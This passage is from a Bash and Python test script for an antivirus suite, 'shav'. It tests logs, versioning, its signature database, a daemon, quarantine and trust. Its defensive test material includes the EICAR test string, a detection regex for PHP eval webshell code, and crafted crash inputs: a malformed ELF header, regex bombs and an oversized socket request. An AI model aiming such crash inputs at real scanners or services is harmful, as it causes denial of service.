os.chdir(sys.argv[1])
spec = u.spec_from_file_location("tshav", "tui/shav_tui.py")
m = u.module_from_spec(spec)
spec.loader.exec_module(m)
rows = m._plugins_rows()
assert len(rows) >= 62, len(rows)
need = {"file", "state", "src", "size", "path"}
assert all(need <= set(r) for r in rows), rows[0]
assert any(a["id"] == "p-toggle" for a in m.ACTIONS)
assert any(a["id"] == "sc-browse" for a in m.ACTIONS), "нет действия «Обзор» в TUI"
assert len(m.ACTIONS) == 362, len(m.ACTIONS)
assert any(a["id"] == "v-rail" for a in m.ACTIONS), "нет действия «панель» в TUI"
PYEOF8
echo "   plugin new, фильтры, JSON, TUI-плагины (362 действия, «Обзор» и панель) — ок"

echo "== 22. 4.5.1: журналы запусков (logs/ДДММГГГГ-runN.log)"
P22="$T/p22"; mkdir -p "$P22/db"
cp db/signatures.db "$P22/db/signatures.db"
S22="SHAV_CONF=$P22/conf SHAV_DB=$P22/db SHAV_STATE=$P22/st SHAV_LOGDIR=$P22/logs"
env $S22 ./shav version >/dev/null 2>&1 || fail "4.5.1: version с журналом"
env $S22 ./shav stats >/dev/null 2>&1 || fail "4.5.1: stats с журналом"
[ -d "$P22/logs" ] || fail "4.5.1: каталог журналов не создан"
FIRST=$(ls -1 "$P22/logs"/*-run1.log 2>/dev/null | head -1)
[ -n "$FIRST" ] || fail "4.5.1: нет файла ДДММГГГГ-run1.log"
case ${FIRST##*/} in
  [0-3][0-9][0-1][0-9]20[0-9][0-9]-run1.log) ;;
  *) fail "4.5.1: имя журнала не ДДММГГГГ-runN.log: ${FIRST##*/}" ;;
esac
grep -q '^# shav' "$FIRST" || fail "4.5.1: нет шапки журнала"
grep -q ' cmd ' "$FIRST" || fail "4.5.1: нет строки команды"
grep -q ' exit ' "$FIRST" || fail "4.5.1: нет кода выхода"
env $S22 ./shav logs path > "$T/lpath22" 2>&1 || fail "4.5.1: logs path"
grep -q "$P22/logs" "$T/lpath22" || fail "4.5.1: logs path не тот каталог"
env $S22 ./shav logs list > "$T/llist22" 2>&1 || fail "4.5.1: logs list"
grep -q 'run2.log' "$T/llist22" || fail "4.5.1: list не показал run2"
env $S22 ./shav logs line test "строка из GUI" || fail "4.5.1: logs line"
env $S22 ./shav logs tail 50 > "$T/ltail22" 2>&1 || fail "4.5.1: logs tail"
grep -q 'строка из GUI' "$T/ltail22" || fail "4.5.1: logs line не попал в журнал"
printf 'log_enabled=0\n' > "$P22/conf"
env $S22 ./shav stats >/dev/null 2>&1 || fail "4.5.1: stats с выключенным журналом"
COUNT=$(ls -1 "$P22/logs"/*-run*.log 2>/dev/null | wc -l | tr -d ' ')
[ "$COUNT" = 2 ] || fail "4.5.1: log_enabled=0 не выключил журнал (файлов $COUNT)"
printf 'log_enabled=1\nlog_keep=1\n' > "$P22/conf"
env $S22 ./shav stats >/dev/null 2>&1 || fail "4.5.1: stats с log_keep=1"
LEFT=$(ls -1 "$P22/logs"/*-run*.log 2>/dev/null | wc -l | tr -d ' ')
[ "$LEFT" -le 1 ] || fail "4.5.1: log_keep не чистит (осталось $LEFT)"
echo "   журналы запусков, шапка/команда/код, logs path|list|tail|line, log_keep — ок"


echo "== 23. 4.6.0: брендинг, логотип и боковая панель"
[ -f assets/shav-logo.svg ] || fail "4.6.0: нет assets/shav-logo.svg"
head -c 200 assets/shav-logo.svg | grep -q '<svg' || fail "4.6.0: логотип не SVG"
grep -q 'assets/shav-logo.svg' install.sh || fail "4.6.0: install.sh не ставит логотип"
grep -q 'gui_sidebar' gui/legacy/shav_gui.py || fail "4.6.0: GUI не помнит режим панели"
grep -q 'def _apply_sidebar' gui/legacy/shav_gui.py || fail "4.6.0: нет режима панели в GUI"
grep -q 'def logo_pixbuf' gui/legacy/shav_gui.py || fail "4.6.0: нет логотипа в GUI"
python3 - "$PWD" <<'PYEOF23'
import sys, types
root = sys.argv[1]
if root not in sys.path: sys.path.insert(0, root)
import importlib.util as u
try:
    import curses
    curses.initscr  # noqa
except Exception:
    pass
spec = u.spec_from_file_location("tshav23", "tui/shav_tui.py")
m = u.module_from_spec(spec)
spec.loader.exec_module(m)
assert len(m.RAIL_LOGO) >= 8, "логотип для панели слишком короткий"
assert len(m.RAIL_ICONS) == len(m.SCREENS), (len(m.RAIL_ICONS), len(m.SCREENS))
assert set(m.RAIL_ICONS) == set(m.SCREENS), "иконки не для всех экранов"
assert any(a["id"] == "v-rail" for a in m.ACTIONS), "нет действия панели"
class Fake:
    headless = False
    rail_mode = "full"
    def gl(self): return m.GL_U
app = Fake()
assert m.App.rail_width(app) == 24
app.rail_mode = "compact"
assert m.App.rail_width(app) == 4
app.headless = True
assert m.App.rail_width(app) == 0
PYEOF23
echo "   логотип SVG, install.sh, режимы панели GUI/TUI, иконки всех экранов — ок"


echo "== 24. 4.6.1: версии ядер независимы от версии связки"
HV=$(sed -n 's/^VERSION="\([0-9][0-9.]*\(-alpha\|-beta\|-rc\)\{0,1\}\)".*/\1/p' shav | head -1)
[ -n "$HV" ] || fail "4.6.1: не нашёл VERSION связки в shav"
case $HV in [0-9]*.[0-9]*.[0-9]*) HVN=$HV ;; [0-9]*.[0-9]*-*) HVN=$HV ;; [0-9]*.[0-9]*) HVN=$HV ;; *) fail "4.6.1: версия связки странная: $HV" ;; esac
./shav version > "$T/ver24" 2>&1 || fail "4.6.1: shav version"
grep -q "^shav $HV (связка)" "$T/ver24" || fail "4.6.1: нет строки версии связки"
grep -q 'ядро py:.*shav-core-py 3.0.0' "$T/ver24" || fail "4.6.1: py-ядро не 3.0.0"
grep -q 'ядро rs:.*shav-scan 0.6.0' "$T/ver24" || fail "4.6.1: rs-ядро не 0.6.0"
grep -q 'ядро cpp:.*shav-db 0.5.1' "$T/ver24" || fail "4.6.1: cpp-ядро не 0.5.1"
grep -q "ядро py:.*$HV" "$T/ver24" && fail "4.6.1: py-ядро повторяет версию связки"
grep -q "ядро rs:.*$HV" "$T/ver24" && fail "4.6.1: rs-ядро повторяет версию связки"
grep -q "ядро cpp:.*$HV" "$T/ver24" && fail "4.6.1: cpp-ядро повторяет версию связки"
grep -q 'CORE_VERSION = "3.0.0"' core-py/shav-core-py || fail "4.6.1: в py-ядре нет CORE_VERSION"
grep -q 'shav-scan 0.6.0' core-rs/src/main.rs || fail "4.6.1: в rs-ядре нет версии 0.6.0"
grep -q 'shav-db 0.5.1' core-cpp/core.cpp || fail "4.6.1: в cpp-ядре нет версии 0.5.1"
echo "   связка $HV, ядра py 3.0.0 · rs 0.6.0 · cpp 0.5.1, совпадений нет — ок"


echo "== 25. 4.6.2: логотип-контур и удаление Windows из исходников"
[ -f assets/shav-logo.svg ] || fail "4.6.2: нет assets/shav-logo.svg"
grep -q '<path' assets/shav-logo.svg || fail "4.6.2: логотип не контурный SVG"
grep -q 'fill-rule="evenodd"' assets/shav-logo.svg || fail "4.6.2: у контура нет evenodd"
grep -q '<rect' assets/shav-logo.svg && fail "4.6.2: в логотипе остались пиксельные rect"
[ -f assets/shav-logo-light.svg ] || fail "4.6.2: нет белой версии логотипа"
[ -f assets/shav-logo-96.png ] || fail "4.6.2: нет PNG 96 для GUI"
[ ! -d win ] || fail "4.6.2: каталог win/ всё ещё в исходниках"
[ ! -f tools/mkwin.sh ] || fail "4.6.2: tools/mkwin.sh всё ещё в исходниках"
[ ! -d assets/brand ] || fail "4.6.2: старые варианты логотипа не удалены"
if grep -qi 'windows' README.md docs/STRUCTURE.md docs/DEVELOPERS.md .gitignore; then
  fail "4.6.2: в доках остались упоминания Windows"
fi
grep -q 'assets/shav-logo.svg' install.sh || fail "4.6.2: install.sh не ставит логотип"
echo "   логотип-контур, PNG, win/ и mkwin.sh удалены, доки чисты — ок"


echo "== 26. 4.6.3: db verify без предупреждений в stderr"
P26="$T/p26"; mkdir -p "$P26/db"
cp db/signatures.db "$P26/db/signatures.db"
env SHAV_DB="$P26/db" ./shav db verify > "$T/dbv26.out" 2> "$T/dbv26.err"
[ "$?" = 0 ] || fail "4.6.3: db verify упал"
grep -q 'записей:' "$T/dbv26.out" || fail "4.6.3: в выводе db verify нет итога"
if grep -qi 'FutureWarning\|Warning' "$T/dbv26.err"; then
  fail "4.6.3: db verify пишет предупреждения в stderr: $(cat "$T/dbv26.err")"
fi
python3 - "$PWD" <<'PYEOF26'
import importlib.util as u
import sys
root = sys.argv[1]
spec = u.spec_from_file_location("ds26", root + "/lib/dbstore.py")
m = u.module_from_spec(spec)
spec.loader.exec_module(m)
r = m.compile_regex(r"<[?]php[[:space:]]*(eval|assert)[[:space:]]*\(")
assert r is not None, "compile_regex не скомпилировал POSIX-паттерн"
hit = r.search("<?php eval ( x ")
assert hit, "regex с [[:space:]] не матчится после трансляции"
PYEOF26
echo "   db verify, нет предупреждений, compile_regex с POSIX-классом — ок"



echo "== 27. 4.6.4-signatures: база пополнена из открытых IOC"
CNT=$(grep -cE '^(H|M|R|F)\|' db/signatures.db)
[ "$CNT" -gt 1000 ] || fail "4.6.4: в базе мало записей ($CNT)"
grep -q '^H|275a021bbf' db/signatures.db || fail "4.6.4: нет EICAR-хэша"
grep -q 'EICAR-Test-String' db/signatures.db || fail "4.6.4: нет EICAR-строки"
grep -q 'Neo23x0' db/signatures.db || fail "4.6.4: нет источника в шапке базы"
P27="$T/p27"; mkdir -p "$P27/db"; cp db/signatures.db "$P27/db/signatures.db"
env SHAV_DB="$P27/db" ./shav db verify > /dev/null 2> "$T/v27.err" || fail "4.6.4: db verify упал"
[ -s "$T/v27.err" ] && fail "4.6.4: db verify пишет в stderr"
echo "   база: $CNT записей, EICAR на месте, verify чист — ок"


echo "== 28. 6.0-alpha: демон shavd (unix-socket, JSON, sqlite history)"
# подстраховка: не должно остаться демона от прошлого запуска
./shav daemon stop >/dev/null 2>&1 || true
# shav daemon status без демона — rc=1
if ./shav daemon status >/dev/null 2>&1; then
  fail "6.0-alpha: daemon status без демона должен падать (rc=1)"
fi
# старт через CLI, ping через протокол
./shav daemon start || fail "6.0-alpha: daemon start"
sleep 1
./shav daemon status > "$T/d28.status" || fail "6.0-alpha: daemon status после старта"
grep -q 'shavd ' "$T/d28.status" || fail "6.0-alpha: в статусе нет shavd"
# rpc ping/subscribe/stats/history
./shav daemon rpc '{"cmd":"ping"}' | grep -q '"ok": true' || fail "6.0-alpha: ping через демон"
./shav daemon rpc '{"cmd":"stats"}' | grep -q '"stats"' || fail "6.0-alpha: stats через демон"
./shav daemon rpc '{"cmd":"history","sha256":"0000000000000000000000000000000000000000000000000000000000000000"}' | grep -q '"history"' || fail "6.0-alpha: history через демон"
# shav history — человекочитаемый вывод
./shav history 0000000000000000000000000000000000000000000000000000000000000000 > "$T/d28.hist" || fail "6.0-alpha: shav history"
grep -q 'sha256:' "$T/d28.hist" || fail "6.0-alpha: shav history не напечатал sha256"
# stop
./shav daemon stop || fail "6.0-alpha: daemon stop"
[ ! -f "$SHAV_STATE/shavd.pid" ] || fail "6.0-alpha: pid-файл остался после stop"
echo "   daemon start/status/rpc/history/stop — ок"


echo "== 29. 6.0-beta: serve-режим py-ядра (повторный скан >= 2x)"
P29="$T/p29"; mkdir -p "$P29"
cp db/signatures.db "$T/p29-sig.db"
python3 - "$P29" <<'PYEOF29A'
import pathlib, sys
p = pathlib.Path(sys.argv[1])
(p / "eicar.txt").write_bytes(
    b"X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*")
(p / "ok.txt").write_text("hello\n")
PYEOF29A
rm -f "$T/p29.cache"
# первый (холодный) и второй (тёплый) скан одним serve-процессом
python3 - "$P29" "$T/p29-sig.db" "$T/p29.cache" <<'PYEOF29'
import json, subprocess, sys, time
path, db, cache = sys.argv[1], sys.argv[2], sys.argv[3]
req = {"cmd": "scan", "path": path, "db": db, "opts": {"cache": cache}}
proc = subprocess.Popen(["bash", "-c", "bin/shav-core-py serve"],
                        stdin=subprocess.PIPE, stdout=subprocess.PIPE,
                        text=True, cwd=".")
def call(r):
    t0 = time.monotonic()
    proc.stdin.write(json.dumps(r) + "\n"); proc.stdin.flush()
    line = proc.stdout.readline()
    dt = time.monotonic() - t0
    resp = json.loads(line)
    return resp, dt
r1, d1 = call(req)
r2, d2 = call(req)
thr = r1.get("stats", {}).get("threats")
if int(thr) != 2:
    sys.exit("serve: threats=%r, ждём 2" % thr)
# устойчивая метрика: берём лучший (минимальный) из нескольких тёплых замеров,
# а не однократное сравнение — защита от флейка на нагруженной машине
warm = [d2]
for _ in range(3):
    _, dw = call(req)
    warm.append(dw)
d2 = min(warm)
if d1 <= 0 or d2 <= 0 or d1 / d2 < 2.0:
    sys.exit("serve: повторный скан не >= 2x (%s vs %s)" % (round(d1,3), round(d2,3)))
proc.terminate()
print("   serve: cold=%.3fs warm=%.3fs ratio=%.1fx threats=%s — ок" % (d1, d2, d1/d2, thr))
PYEOF29
echo "   serve py (bin/shav-core-py 3.0.0), повторный скан ускоряется — ок"


echo "== 30. 6.0-beta: drill EICAR через демон < 5с и история вердиктов"
P30="$T/p30"; mkdir -p "$P30"
python3 - "$P30" <<'PYEOF30A'
import pathlib, sys
p = pathlib.Path(sys.argv[1])
(p / "eicar.txt").write_bytes(
    b"X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*")
PYEOF30A
mkdir -p "$T/p30-db" "$T/p30-state"
cp db/signatures.db "$T/p30-db/signatures.db"
SHAV_DB="$T/p30-db" SHAV_STATE="$T/p30-state" PATH="$PWD/bin:$PATH" ./shav daemon start >/dev/null 2>&1 || fail "6.0-beta: daemon start"
sleep 1
HASH=275a021bbfb6489e54d471899f7db9d1663fc695ec2fe2a2c4538aabf651fd0f
SHAV_DB="$T/p30-db" SHAV_STATE="$T/p30-state" PATH="$PWD/bin:$PATH" python3 - "$P30" "$HASH" <<'PYEOF30' || fail "6.0-beta: drill EICAR через демон"
import json, os, subprocess, sys, time
path, want_hash = sys.argv[1], sys.argv[2]
env = dict(os.environ)
def rpc(req):
    r = subprocess.run(["./shav", "daemon", "rpc", json.dumps(req)],
                       capture_output=True, text=True, env=env, cwd=".")
    lines = (r.stdout or "").strip().splitlines()
    return json.loads(lines[-1]) if lines else {}
t0 = time.monotonic()
r = rpc({"cmd": "scan", "path": path, "opts": {"engine": "py"}})
drill = time.monotonic() - t0
names = [f.get("name", "") for f in (r.get("report") or {}).get("findings", [])]
if "EICAR-Test-File" not in names:
    sys.exit("нет EICAR в findings: %r" % names)
if drill >= 5.0:
    sys.exit("drill %.2f с >= 5с" % drill)
h = rpc({"cmd": "history", "sha256": want_hash})
vs = (h.get("history") or {}).get("verdicts", [])
if not vs:
    sys.exit("история пуста после скана EICAR")
print("   drill: %.2fs < 5с; история EICAR: %d вердиктов — ок" % (drill, len(vs)))
PYEOF30
SHAV_DB="$T/p30-db" SHAV_STATE="$T/p30-state" ./shav daemon stop >/dev/null 2>&1 || true
echo "   drill EICAR < 5с, история вердиктов пишется — ок"


echo "== 31. 6.0-rc: undo карантина 20/20 через демон"
P31="$T/p31"; mkdir -p "$P31"
mkdir -p "$T/p31-db" "$T/p31-state"
cp db/signatures.db "$T/p31-db/signatures.db"
python3 - "$P31" <<'PYEOF31A'
import pathlib, sys
p = pathlib.Path(sys.argv[1])
for i in range(1, 21):
    (p / ("f%d.txt" % i)).write_bytes(
        b"X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*")
PYEOF31A
SHAV_DB="$T/p31-db" SHAV_STATE="$T/p31-state" PATH="$PWD/bin:$PATH" ./shav daemon start >/dev/null 2>&1 || fail "6.0-rc: daemon start"
sleep 1
SHAV_DB="$T/p31-db" SHAV_STATE="$T/p31-state" PATH="$PWD/bin:$PATH" python3 - "$P31" <<'PYEOF31' || fail "6.0-rc: undo 20/20"
import glob, json, os, subprocess, sys
path = sys.argv[1]
env = dict(os.environ)
def rpc(req):
    r = subprocess.run(["./shav", "daemon", "rpc", json.dumps(req)],
                       capture_output=True, text=True, env=env, cwd=".")
    lines = (r.stdout or "").strip().splitlines()
    return json.loads(lines[-1]) if lines else {}
for i in range(1, 21):
    r = rpc({"cmd": "action", "act": "quarantine", "path": "%s/f%d.txt" % (path, i)})
    if not r.get("ok"):
        sys.exit("quarantine %d: %r" % (i, r))
mfile = os.path.join(env["SHAV_STATE"], "quarantine", "manifest.db")
qids = [ln.split("|")[0] for ln in open(mfile) if ln.strip()]
if len(qids) < 20:
    sys.exit("в карантине %d, ждём 20" % len(qids))
restored = sum(1 for qid in qids
               if rpc({"cmd": "action", "act": "undo", "id": qid}).get("restored"))
if restored < 20:
    sys.exit("undo вернул %d/20" % restored)
if len(glob.glob(path + "/f*.txt")) < 20:
    sys.exit("файлы не вернулись после undo")
print("   карантин 20, undo вернул %d/20, файлы на месте — ок" % restored)
PYEOF31
SHAV_DB="$T/p31-db" SHAV_STATE="$T/p31-state" ./shav daemon stop >/dev/null 2>&1 || true
echo "   undo 20/20 — ок"


echo "== 32. 6.0-rc: trust через демон, паритет py/rs на EICAR"
# подстраховка: не должно остаться демона от прошлой секции
SHAV_DB="$T/p31-db" SHAV_STATE="$T/p31-state" ./shav daemon stop >/dev/null 2>&1 || true
P32="$T/p32"; mkdir -p "$P32"
mkdir -p "$T/p32-db" "$T/p32-state"
cp db/signatures.db "$T/p32-db/signatures.db"
python3 - "$P32" <<'PYEOF32A'
import pathlib, sys
p = pathlib.Path(sys.argv[1])
(p / "eicar.txt").write_bytes(
    b"X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*")
PYEOF32A
HASH=275a021bbfb6489e54d471899f7db9d1663fc695ec2fe2a2c4538aabf651fd0f
SHAV_DB="$T/p32-db" SHAV_STATE="$T/p32-state" PATH="$PWD/bin:$PATH" ./shav daemon start >/dev/null 2>&1 || fail "6.0-rc: daemon start"
# ждём готовность демона (serve-ядро прогревается при старте)
OK=0
for i in $(seq 1 40); do
  if SHAV_DB="$T/p32-db" SHAV_STATE="$T/p32-state" PATH="$PWD/bin:$PATH" \
     ./shav daemon rpc '{"cmd":"ping"}' >/dev/null 2>&1; then
    OK=1; break
  fi
  sleep 1
done
[ "$OK" = 1 ] || fail "6.0-rc: демон не поднялся"
SHAV_DB="$T/p32-db" SHAV_STATE="$T/p32-state" PATH="$PWD/bin:$PATH" python3 - "$P32" "$HASH" <<'PYEOF32' || fail "6.0-rc: trust/паритет"
import json, os, subprocess, sys, time
path, want = sys.argv[1], sys.argv[2]
env = dict(os.environ)
def rpc(req):
    # retry: на шумном CI-раннере демон может отвечать с задержкой;
    # scan-запрос не крутим в цикле — он выполняется секунды
    last = {}
    n = 30 if req.get("cmd") != "scan" else 1
    for _ in range(n):
        r = subprocess.run(["./shav", "daemon", "rpc", json.dumps(req)],
                           capture_output=True, text=True, env=env, cwd=".")
        lines = (r.stdout or "").strip().splitlines()
        try:
            last = json.loads(lines[-1]) if lines else {}
        except ValueError:
            last = {}
        if last and (last.get("ok") is not None or "error" in last):
            return last
        time.sleep(1.0)
    return last
# trust
r = rpc({"cmd": "action", "act": "trust", "sha256": want})
if r.get("trust") != "trusted":
    sys.exit("trust не установлен: %r" % r)
# история: ждём появления trusted (демон под нагрузкой может отвечать с задержкой)
h = None
for _ in range(30):
    h = rpc({"cmd": "history", "sha256": want})
    if (h.get("history") or {}).get("trust") == "trusted":
        break
    time.sleep(1.0)
if not h or (h.get("history") or {}).get("trust") != "trusted":
    sys.exit("история не хранит trusted: %r" % h)
# undo хэша сбрасывает
r = rpc({"cmd": "action", "act": "undo", "sha256": want})
h2 = rpc({"cmd": "history", "sha256": want})
if (h2.get("history") or {}).get("trust") != "unknown":
    sys.exit("undo не сбросил trust: %r" % h2)
# паритет py/rs: оба ядра находят EICAR
for eng in ("py", "rs"):
    r = rpc({"cmd": "scan", "path": path, "opts": {"engine": eng}})
    names = [f.get("name", "") for f in (r.get("report") or {}).get("findings", [])]
    if "EICAR-Test-File" not in names:
        sys.exit("engine=%s не нашёл EICAR: %r" % (eng, names))
print("   trust->trusted, undo->unknown, py и rs находят EICAR — ок")
PYEOF32
SHAV_DB="$T/p32-db" SHAV_STATE="$T/p32-state" ./shav daemon stop >/dev/null 2>&1 || true
echo "   trust/паритет py-rs — ок"


echo "== 33. 6.0: p95 ответа демона < 50 мс (ping/history, локальный сокет)"
P33="$T/p33"; mkdir -p "$P33"
# подстраховка: не должно остаться демона от прошлой секции
SHAV_DB="$T/p32-db" SHAV_STATE="$T/p32-state" ./shav daemon stop >/dev/null 2>&1 || true
mkdir -p "$T/p33-db" "$T/p33-state"
cp db/signatures.db "$T/p33-db/signatures.db"
SHAV_DB="$T/p33-db" SHAV_STATE="$T/p33-state" PATH="$PWD/bin:$PATH" ./shav daemon start >/dev/null 2>&1 || fail "6.0: daemon start"
# ждём готовность демона (сокет появляется после прогрева serve-ядра)
OK=0
for i in $(seq 1 40); do
  if SHAV_DB="$T/p33-db" SHAV_STATE="$T/p33-state" PATH="$PWD/bin:$PATH" \
     ./shav daemon rpc '{"cmd":"ping"}' >/dev/null 2>&1; then
    OK=1; break
  fi
  sleep 1
done
[ "$OK" = 1 ] || fail "6.0: демон не поднялся (секция 33)"
SHAV_DB="$T/p33-db" SHAV_STATE="$T/p33-state" PATH="$PWD/bin:$PATH" python3 - <<'PYEOF33' || fail "6.0: p95 > 50мс"
import json, os, socket, sys, time
sock = os.path.join(os.environ.get("XDG_RUNTIME_DIR", "/run/user/%s" % os.getuid()), "shav.sock")
def rpc(req):
    c = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
    c.connect(sock)
    t0 = time.monotonic()
    c.sendall((json.dumps(req) + "\n").encode())
    buf = b""
    while True:
        chunk = c.recv(65536)
        if not chunk: break
        buf += chunk
        if b"\n" in buf: break
    c.close()
    return time.monotonic() - t0
for _ in range(5):
    rpc({"cmd": "ping"})
ts = sorted(rpc({"cmd": "ping"}) for _ in range(30))
p95 = ts[int(len(ts) * 0.95)] * 1000
if p95 > 50:
    sys.exit("ping p95=%.1fms > 50мс" % p95)
rpc({"cmd": "action", "act": "trust",
     "sha256": "275a021bbfb6489e54d471899f7db9d1663fc695ec2fe2a2c4538aabf651fd0f"})
ts2 = sorted(rpc({"cmd": "history",
                  "sha256": "275a021bbfb6489e54d471899f7db9d1663fc695ec2fe2a2c4538aabf651fd0f"})
             for _ in range(30))
p952 = ts2[int(len(ts2) * 0.95)] * 1000
if p952 > 50:
    sys.exit("history p95=%.1fms > 50мс" % p952)
print("   ping p95=%.1fms · history p95=%.1fms — ок" % (p95, p952))
PYEOF33
SHAV_DB="$T/p33-db" SHAV_STATE="$T/p33-state" ./shav daemon stop >/dev/null 2>&1 || true
echo "   p95 < 50мс (ping/history) — ок"


echo "== 34. 6.0: подъём serve-ядра < 10с (сборка движка через демон)"
P34="$T/p34"; mkdir -p "$P34"
# подстраховка: не должно остаться демона от прошлой секции
SHAV_DB="$T/p33-db" SHAV_STATE="$T/p33-state" ./shav daemon stop >/dev/null 2>&1 || true
mkdir -p "$T/p34-db" "$T/p34-state"
cp db/signatures.db "$T/p34-db/signatures.db"
T0=$(date +%s)
SHAV_DB="$T/p34-db" SHAV_STATE="$T/p34-state" PATH="$PWD/bin:$PATH" ./shav daemon start >/dev/null 2>&1 || fail "6.0: daemon start"
# ждём готовность serve: первый ping ок и serve готов (history по EICAR-хэшу)
OK=0
for i in $(seq 1 40); do
  if SHAV_DB="$T/p34-db" SHAV_STATE="$T/p34-state" PATH="$PWD/bin:$PATH" \
     ./shav daemon rpc '{"cmd":"ping"}' >/dev/null 2>&1; then
    OK=1; break
  fi
  sleep 1
done
T1=$(date +%s)
EL=$((T1 - T0))
[ "$OK" = 1 ] || fail "6.0: демон не поднялся за 40с"
[ "$EL" -lt 10 ] || fail "6.0: подъём движка $EL с >= 10с"
SHAV_DB="$T/p34-db" SHAV_STATE="$T/p34-state" ./shav daemon stop >/dev/null 2>&1 || true
echo "   подъём serve-ядра: ${EL}с < 10с — ок"

echo "== 35. аудит: крафтовые входы не роняют ядра, карантин и демон"
P35="$T/p35"; mkdir -p "$P35"
mkdir -p "$T/p35-db" "$T/p35-state"
cp db/signatures.db "$T/p35-db/signatures.db"
python3 - "$P35" <<'PYEOF35'
import pathlib, struct, sys
p = pathlib.Path(sys.argv[1])
# ELF с phoff = usize::MAX — раньше валил rs-ядро (panic, код 101)
h = bytearray(64); h[0:4] = b"\x7fELF"; h[4] = 2; h[5] = 1; h[6] = 1
struct.pack_into("<H", h, 0x10, 2); struct.pack_into("<H", h, 0x12, 0x3e)
struct.pack_into("<H", h, 0x36, 56); struct.pack_into("<H", h, 0x38, 2)
struct.pack_into("<Q", h, 0x20, 0xFFFFFFFFFFFFFFFF)
(p / "crash.elf").write_bytes(bytes(h))
# база с глубокими скобками и с огромным повтором — раньше стек/память
(p / "deep.db").write_text("R|" + "("*20000 + "a" + ")"*20000 + "|Deep|low\n")
(p / "big.db").write_text("R|a{1,2000000}|Big|low\n")
(p / "plain.txt").write_text("hello a world\n")
PYEOF35
if [ -x bin/shav-scan ]; then
  rc=0; bin/shav-scan scan "$P35/crash.elf" >/dev/null 2>&1 || rc=$?
  [ "$rc" -lt 100 ] || fail "аудит: крафтовый ELF роняет rs-ядро (код $rc)"
  rc=0; bin/shav-scan scan --db "$P35/deep.db" "$P35/plain.txt" >/dev/null 2>&1 || rc=$?
  [ "$rc" -lt 100 ] || fail "аудит: глубокая regex-база роняет rs (код $rc)"
  rc=0; bin/shav-scan scan --db "$P35/big.db" "$P35/plain.txt" >/dev/null 2>&1 || rc=$?
  [ "$rc" -lt 100 ] || fail "аудит: повтор {m,n} роняет rs (код $rc)"
fi
rc=0; python3 core-py/shav-core-py scan --db "$P35/deep.db" "$P35/plain.txt" >/dev/null 2>&1 || rc=$?
[ "$rc" -lt 100 ] || fail "аудит: глубокая regex-база роняет py (код $rc)"
# старый 4-польный манифест карантина: дата не должна стать sha256
QF="$T/p35-state/quarantine"; mkdir -p "$QF"
printf 'oldid|/tmp/old.txt|EICAR|2026-12-10 21:02:20\n' > "$QF/manifest.db"
printf 'x' > "$QF/oldid"
TAB=$(printf '\t')
_q=$(SHAV_CONF="$T/p35-c.conf" SHAV_DB="$T/p35-db" SHAV_STATE="$T/p35-state" ./shav quarantine list)
printf '%s\n' "$_q" | grep -q "QITEM${TAB}oldid${TAB}/tmp/old.txt${TAB}EICAR${TAB}2026-12-10 21:02:20${TAB}" \
  || fail "аудит: старый манифест разобран неверно: $_q"
# reconcile --apply удаляет orphan-файл
printf 'orphan' > "$QF/orphan.bin"
SHAV_CONF="$T/p35-c.conf" SHAV_DB="$T/p35-db" SHAV_STATE="$T/p35-state" \
  ./shav quarantine reconcile --apply >/dev/null 2>&1 || :
[ ! -e "$QF/orphan.bin" ] || fail "аудит: reconcile --apply не удалил orphan-файл"
[ -e "$QF/oldid" ] || fail "аудит: reconcile --apply удалил файл с записью"
# журналы с пробелом в пути
mkdir -p "$T/p35 logs"
printf '#1\n' > "$T/p35 logs/11122026-run1.log"
printf '#2\n' > "$T/p35 logs/11122026-run2.log"
[ "$(SHAV_CONF="$T/p35-c.conf" SHAV_DB="$T/p35-db" SHAV_STATE="$T/p35-state" \
       SHAV_LOGDIR="$T/p35 logs" ./shav logs list | grep -c 'run.*\.log')" = 2 ] \
  || fail "аудит: logs list ломается на пути с пробелом"
# help: фактическое ядро, GTK4 и новые команды
SHAV_CONF="$T/p35-c.conf" SHAV_DB="$T/p35-db" SHAV_STATE="$T/p35-state" \
  ./shav help | grep -q 'GTK4' || fail "аудит: help не упоминает GTK4"
SHAV_CONF="$T/p35-c.conf" SHAV_DB="$T/p35-db" SHAV_STATE="$T/p35-state" \
  ./shav help | grep -q 'diff-reports' || fail "аудит: help без diff-reports"
# демон: слишком длинный запрос — JSON-ошибка, затем ping работает
SK35="$T/p35-run/shav.sock"; mkdir -p "$T/p35-run"
SHAVD_SOCKET="$SK35" SHAV_CONF="$T/p35-c.conf" SHAV_DB="$T/p35-db" SHAV_STATE="$T/p35-state" \
  PATH="$PWD/bin:$PATH" ./shav daemon start >/dev/null 2>&1 || fail "аудит: daemon start"
_n=0; while [ ! -S "$SK35" ] && [ "$_n" -lt 40 ]; do _n=$((_n+1)); sleep 0.5; done
SHAVD_SOCKET="$SK35" python3 - <<'PYEOF35D' || fail "аудит: длинный запрос к демону"
import os, socket, sys
sk = os.environ["SHAVD_SOCKET"]
c = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM); c.settimeout(20); c.connect(sk)
try:
    c.sendall(b'{"cmd":"ping","pad":"' + b"x"*200000 + b'"}\n')
except (BrokenPipeError, ConnectionResetError):
    # демон уже ответил JSON-ошибкой и закрыл соединение, пока клиент дописывал
    pass
resp = c.recv(4096).decode("utf-8", "replace")
c.close()
if '"error"' not in resp:
    sys.exit("ожидали JSON-ошибку, получили: %r" % resp[:120])
c = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM); c.settimeout(20); c.connect(sk)
c.sendall(b'{"cmd":"ping"}\n'); ok = c.recv(4096).decode("utf-8", "replace"); c.close()
if '"ok": true' not in ok:
    sys.exit("после длинного запроса ping не работает: %r" % ok[:120])
PYEOF35D
SHAVD_SOCKET="$SK35" SHAV_CONF="$T/p35-c.conf" SHAV_DB="$T/p35-db" SHAV_STATE="$T/p35-state" \
  ./shav daemon stop >/dev/null 2>&1 || :
echo "   крафтовые ELF/regex, карантин, журналы, help и длинный запрос — ок"

echo "== 36. пакеты: архив без git и .deb собираются из исходников"
# архив релиза: даже вне git-чекаута содержит ядра-исходники и не тащит bin/
